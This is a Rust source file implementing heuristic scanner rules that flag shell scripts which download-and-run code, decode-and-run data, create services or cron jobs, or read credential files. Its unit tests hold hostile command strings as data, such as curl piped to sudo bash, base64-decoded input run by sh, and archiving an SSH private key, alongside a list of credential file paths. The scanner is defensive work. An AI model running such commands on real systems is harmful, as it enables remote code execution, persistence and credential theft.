//! Static rules for scripts.
//!
//! The rules are heuristics on text. A script can hide its function, so a script without a
//! finding is not proven to be safe.

use std::collections::{BTreeSet, HashMap};

/// Largest number of findings for one script.
pub const MAX_FINDINGS: usize = 500;
const MAX_HOST_CHARS: usize = 200;
/// The verdict compares the hosts with the source of the sample. With more than
/// one entry, a shortened list still shows that there is a different host.
const MAX_HOSTS: usize = 20;
const INTERPRETERS: &[&str] = &[
    "sh", "bash", "dash", "ash", "ksh", "zsh", "python", "python3", "perl", "ruby", "node",
];
const CREDENTIAL_FILES: &[&str] = &[
    "/etc/shadow",
    ".ssh/id_",
    ".aws/credentials",
    ".config/gcloud",
    ".docker/config.json",
    ".git-credentials",
    ".gnupg/private-keys",
    ".kube/config",
    ".netrc",
];
const SERVICE_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
    ".config/systemd/user",
    ".config/autostart",
    "/etc/init.d/",
    "/etc/cron.",
    "/var/spool/cron",
];

/// What a script does.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Rule {
    /// Downloads a file and starts it.
    DownloadExecute,
    /// Decodes data and starts it.
    DecodeExecute,
    /// Makes a service, timer or cron entry.
    ServiceCreate,
    /// Reads a credential file.
    CredentialRead,
}

/// One match of a rule.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    /// Rule that matched.
    pub rule: Rule,
    /// Line number.
    pub line: u32,
    /// Hosts of the download.
    pub hosts: Vec<String>,
}

/// Applies the Zorva script rules. The result has at most
/// `MAX_FINDINGS + 1` entries, so the caller can see that there are more.
#[must_use]
pub fn find(text: &str) -> Vec<Finding> {
    let all_hosts = url_hosts(text);
    // Hosts for each downloaded file. `None` means that a download had no
    // literal URL. A later download adds hosts and does not remove them,
    // because the script does not have to run each line.
    let mut downloads: HashMap<String, Option<BTreeSet<String>>> = HashMap::new();
    let mut findings = Vec::new();
    for (line, statement) in statements(text) {
        if findings.len() > MAX_FINDINGS {
            break;
        }
        let words = words(&statement);
        let is_download = words.iter().any(|word| is_downloader(word));
        let mut add = |rule, hosts| {
            findings.push(Finding { rule, line, hosts });
        };
        let starts_output = starts_output(&statement);
        if is_download && starts_output {
            let hosts = url_hosts(&statement);
            add(
                Rule::DownloadExecute,
                if hosts.is_empty() {
                    all_hosts.clone()
                } else {
                    hosts
                },
            );
        } else {
            // One statement can start more than one downloaded file.
            let mut started = started_files(&statement)
                .filter_map(|file| downloads.get(file))
                .peekable();
            if started.peek().is_some() {
                let hosts: Option<Vec<&BTreeSet<String>>> = started.map(Option::as_ref).collect();
                let hosts = hosts.map_or_else(
                    || all_hosts.clone(),
                    |hosts| {
                        let hosts: BTreeSet<&String> = hosts.into_iter().flatten().collect();
                        hosts.into_iter().take(MAX_HOSTS).cloned().collect()
                    },
                );
                add(Rule::DownloadExecute, hosts);
            }
        }
        if is_decoder(&statement, &words) && starts_output {
            add(Rule::DecodeExecute, Vec::new());
        }
        if creates_service(&statement, &words) {
            add(Rule::ServiceCreate, Vec::new());
        }
        if CREDENTIAL_FILES.iter().any(|file| statement.contains(file)) {
            add(Rule::CredentialRead, Vec::new());
        }
        if is_download && let Some(file) = download_target(&words) {
            let hosts = url_hosts(&statement);
            let known = downloads
                .entry(file)
                .or_insert_with(|| Some(BTreeSet::new()));
            if hosts.is_empty() {
                *known = None;
            } else if let Some(known) = known {
                known.extend(hosts);
            }
        }
    }
    findings.truncate(MAX_FINDINGS + 1);
    findings
}

/// Joins continued lines and removes comment lines. The number is the first
/// line of the statement.
fn statements(text: &str) -> Vec<(u32, String)> {
    let mut result = Vec::new();
    let mut open: Option<(u32, String)> = None;
    for (number, line) in (1u32..).zip(text.lines()) {
        if open.is_none() && line.trim_start().starts_with('#') {
            continue;
        }
        let (part, continues) = match line.strip_suffix('\\') {
            Some(part) => (part, true),
            None => (line, false),
        };
        let statement = open.get_or_insert_with(|| (number, String::new()));
        statement.1.push_str(part);
        if !continues {
            result.extend(open.take());
        }
    }
    result.extend(open);
    result
}

fn words(statement: &str) -> Vec<&str> {
    statement
        .split(|character: char| character.is_whitespace() || "|&;()`<>\"'".contains(character))
        .filter(|word| !word.is_empty())
        .collect()
}

fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

fn is_interpreter(word: &str) -> bool {
    INTERPRETERS.contains(&base_name(word))
}

fn is_downloader(word: &str) -> bool {
    matches!(base_name(word), "curl" | "wget") || word.contains("urlopen") || word == "requests.get"
}

fn is_decoder(statement: &str, words: &[&str]) -> bool {
    if statement.contains("b64decode") || statement.contains("decode_base64") {
        return true;
    }
    let has = |name: &str| words.iter().any(|word| base_name(word) == name);
    let decodes = words
        .iter()
        .any(|word| matches!(*word, "-d" | "-D" | "--decode" | "-di"));
    ((has("base64") || has("base32") || has("openssl")) && decodes)
        || (has("xxd") && words.iter().any(|word| word.starts_with("-r")))
}

/// The first word of a command without `sudo`, `env` and assignments.
fn command_name(command: &str) -> Option<&str> {
    command
        .split_whitespace()
        .map(|word| word.trim_matches(['"', '\'']))
        .find(|word| {
            !matches!(
                *word,
                "sudo" | "env" | "exec" | "nohup" | "then" | "do" | "&&" | "{"
            ) && !word.starts_with('-')
                && !word.contains('=')
        })
}

/// Splits a statement at `;`, `&&` and `||`, and then at `|`.
fn pipelines(statement: &str) -> impl Iterator<Item = Vec<&str>> {
    statement
        .split(';')
        .flat_map(|part| part.split("&&"))
        .flat_map(|part| part.split("||"))
        .map(|pipeline| pipeline.split('|').collect())
}

/// The statement starts the output of another command.
fn starts_output(statement: &str) -> bool {
    let pipe = pipelines(statement).any(|commands| {
        commands
            .iter()
            .skip(1)
            .any(|command| command_name(command).is_some_and(is_interpreter))
    });
    let substitution = ["$(", "`", "<("]
        .iter()
        .any(|marker| statement.contains(marker))
        && pipelines(statement).any(|commands| {
            commands
                .first()
                .and_then(|command| command_name(command))
                .is_some_and(|name| is_interpreter(name) || matches!(name, "eval" | "source" | "."))
        });
    let call = ["exec(", "eval("]
        .iter()
        .any(|marker| statement.contains(marker));
    pipe || substitution || call
}

/// Files that the statement starts or makes executable.
fn started_files(statement: &str) -> impl Iterator<Item = &str> {
    pipelines(statement).flatten().flat_map(|command| {
        let name = command_name(command);
        let has_file_arguments = name
            .is_some_and(|name| is_interpreter(name) || matches!(name, "chmod" | "source" | "."));
        let arguments = command
            .split_whitespace()
            .map(|word| word.trim_matches(['"', '\'']))
            .filter(move |_| has_file_arguments);
        name.into_iter()
            .chain(arguments)
            .map(|word| word.trim_start_matches("./"))
    })
}

fn download_target(words: &[&str]) -> Option<String> {
    let mut words = words.iter();
    while let Some(word) = words.next() {
        let target = match *word {
            "-o" | "-O" | "--output" | "--output-document" => words.next().copied(),
            other => other
                .strip_prefix("--output=")
                .or_else(|| other.strip_prefix("--output-document="))
                // Combined short options, for example `-fsSLo file`.
                .or_else(|| {
                    (other.len() > 2
                        && other.starts_with('-')
                        && !other.starts_with("--")
                        && other.ends_with('o'))
                    .then(|| words.next().copied())
                    .flatten()
                }),
        };
        if let Some(target) = target
            && target != "-"
            && !target.contains("://")
        {
            return Some(target.trim_start_matches("./").to_owned());
        }
    }
    None
}

fn creates_service(statement: &str, words: &[&str]) -> bool {
    let has = |name: &str| words.iter().any(|word| base_name(word) == name);
    let enables = has("systemctl") && words.contains(&"enable");
    let writes = statement.contains('>')
        || ["cp", "install", "ln", "mv", "tee"]
            .iter()
            .any(|name| has(name));
    enables
        || (writes && SERVICE_DIRS.iter().any(|dir| statement.contains(dir)))
        || (has("crontab") && !words.contains(&"-l"))
}

fn url_hosts(text: &str) -> Vec<String> {
    let mut hosts: Vec<String> = ["https://", "http://", "ftp://"]
        .iter()
        .flat_map(|scheme| text.split(scheme).skip(1))
        .filter_map(|rest| {
            let authority = rest
                .split(|character: char| {
                    character.is_whitespace() || "/\"'`)?#|;&<>\\".contains(character)
                })
                .next()?;
            let host = authority.rsplit('@').next()?.split(':').next()?;
            (!host.is_empty()).then(|| {
                host.chars()
                    .take(MAX_HOST_CHARS)
                    .collect::<String>()
                    .to_ascii_lowercase()
            })
        })
        .collect();
    hosts.sort();
    hosts.dedup();
    hosts.truncate(MAX_HOSTS);
    hosts
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(text: &str) -> Vec<Rule> {
        find(text).into_iter().map(|finding| finding.rule).collect()
    }

    #[test]
    fn a_download_that_starts_is_found_with_its_host() {
        for text in [
            "curl -fsSL https://Example.com:8443/i.sh | sudo bash -s -- -y",
            "wget -qO- https://example.com/i.sh | sh",
            "curl https://example.com/i.sh \\\n  | sh",
            "bash <(curl -s https://example.com/i.sh)",
            "sh -c \"$(curl -fsSL https://example.com/i.sh)\"",
            "eval \"$(wget -qO- https://example.com/i.sh)\"",
            "curl -o /tmp/x https://example.com/x\nchmod +x /tmp/x\n",
            "curl -fsSLo x https://example.com/x && true\n./x\n",
            "wget -O \"$tmp/x\" https://example.com/x\nsh \"$tmp/x\"\n",
            "exec(urllib.request.urlopen('https://example.com/a.py').read())",
        ] {
            let findings = find(text);
            assert_eq!(findings.len(), 1, "{text}: {findings:?}");
            assert_eq!(findings[0].rule, Rule::DownloadExecute, "{text}");
            assert_eq!(findings[0].hosts, ["example.com"], "{text}");
        }
    }

    #[test]
    fn a_url_with_a_user_name_does_not_hide_the_host() {
        assert_eq!(
            url_hosts("https://good.example@evil.example/x"),
            ["evil.example"]
        );
    }

    #[test]
    fn normal_script_lines_have_no_finding() {
        for text in [
            "curl -fsSL https://example.com/data.json | jq .version",
            "curl -o data.json https://example.com/data.json\ncat data.json",
            "# curl https://example.com | sh",
            "echo \"$(date)\" | tee log",
            "base64 -d input > output",
            "crontab -l",
            "systemctl status sshd",
            "sh ./configure || exit 1",
        ] {
            assert_eq!(rules(text), [], "{text}");
        }
    }

    #[test]
    fn decoded_data_that_starts_is_found() {
        for text in [
            "echo aGk= | base64 -d | sh",
            "eval \"$(echo aGk= | base64 --decode)\"",
            "exec(base64.b64decode('aGk='))",
            "echo 6869 | xxd -r -p | bash",
        ] {
            assert_eq!(rules(text), [Rule::DecodeExecute], "{text}");
        }
    }

    #[test]
    fn services_and_credentials_are_found() {
        for text in [
            "systemctl enable --now tool.service",
            "cat > /etc/systemd/system/tool.service <<EOF",
            "echo '* * * * * x' | crontab -",
            "cp a.desktop ~/.config/autostart/",
        ] {
            assert_eq!(rules(text), [Rule::ServiceCreate], "{text}");
        }
        assert_eq!(
            rules("tar cz ~/.ssh/id_ed25519 > k"),
            [Rule::CredentialRead]
        );
    }

    #[test]
    fn a_second_download_to_the_same_file_does_not_hide_the_first_host() {
        let findings =
            find("curl -o x https://bad.example/x\ncurl -o x https://good.example/x\nsh ./x\n");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].hosts, ["bad.example", "good.example"]);
    }

    #[test]
    fn a_statement_that_starts_two_files_has_the_hosts_of_both() {
        let findings = find(
            "curl -o bad https://bad.example/x\ncurl -o good https://good.example/x\nsh good; sh bad\n",
        );
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].hosts, ["bad.example", "good.example"]);
    }

    #[test]
    fn a_large_script_has_bounded_work_and_findings() {
        use std::fmt::Write as _;
        let mut text = String::new();
        for number in 0..4000 {
            writeln!(text, "curl -o f{number} https://h{number}.example/x").unwrap();
            writeln!(text, "curl \"$u\" | sh").unwrap();
        }
        let started = std::time::Instant::now();
        let findings = find(&text);
        assert!(started.elapsed() < std::time::Duration::from_secs(5));
        assert!(findings.len() <= MAX_FINDINGS + 1, "{}", findings.len());
        assert!(findings.iter().all(|finding| finding.hosts.len() <= 20));
    }

    #[test]
    fn line_numbers_are_the_start_of_the_statement() {
        let findings = find("#!/bin/sh\n\ncurl https://a.example/x \\\n | sh\n");
        assert_eq!(findings[0].line, 3);
    }
}
